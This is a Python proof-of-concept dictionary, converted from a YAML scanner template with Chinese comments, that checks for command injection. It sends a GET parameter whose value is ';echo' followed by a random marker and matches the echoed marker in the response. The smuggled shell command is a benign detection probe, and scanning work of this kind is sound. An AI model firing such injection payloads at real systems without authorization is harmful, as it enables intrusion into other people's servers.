# -*- coding: utf-8 -*-
# POC: 命令注入(echo 回显标记)  [severity: critical]
# 源文件: cmdi-echo-marker.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'cmdi-echo-marker',
 'info': {'name': '命令注入(echo 回显标记)', 'author': 'vuln4', 'severity': 'critical', 'tags': 'cmdi,rce'},
 'http': [{'method': 'GET',
           'path': ['{{TargetURL}}?{{param}}=;echo vuln4marker{{randstr_6}}'],
           'matchers-condition': 'and',
           'matchers': [{'type': 'regex', 'part': 'body', 'regex': ['vuln4marker[a-z0-9]{6}']}]}]}
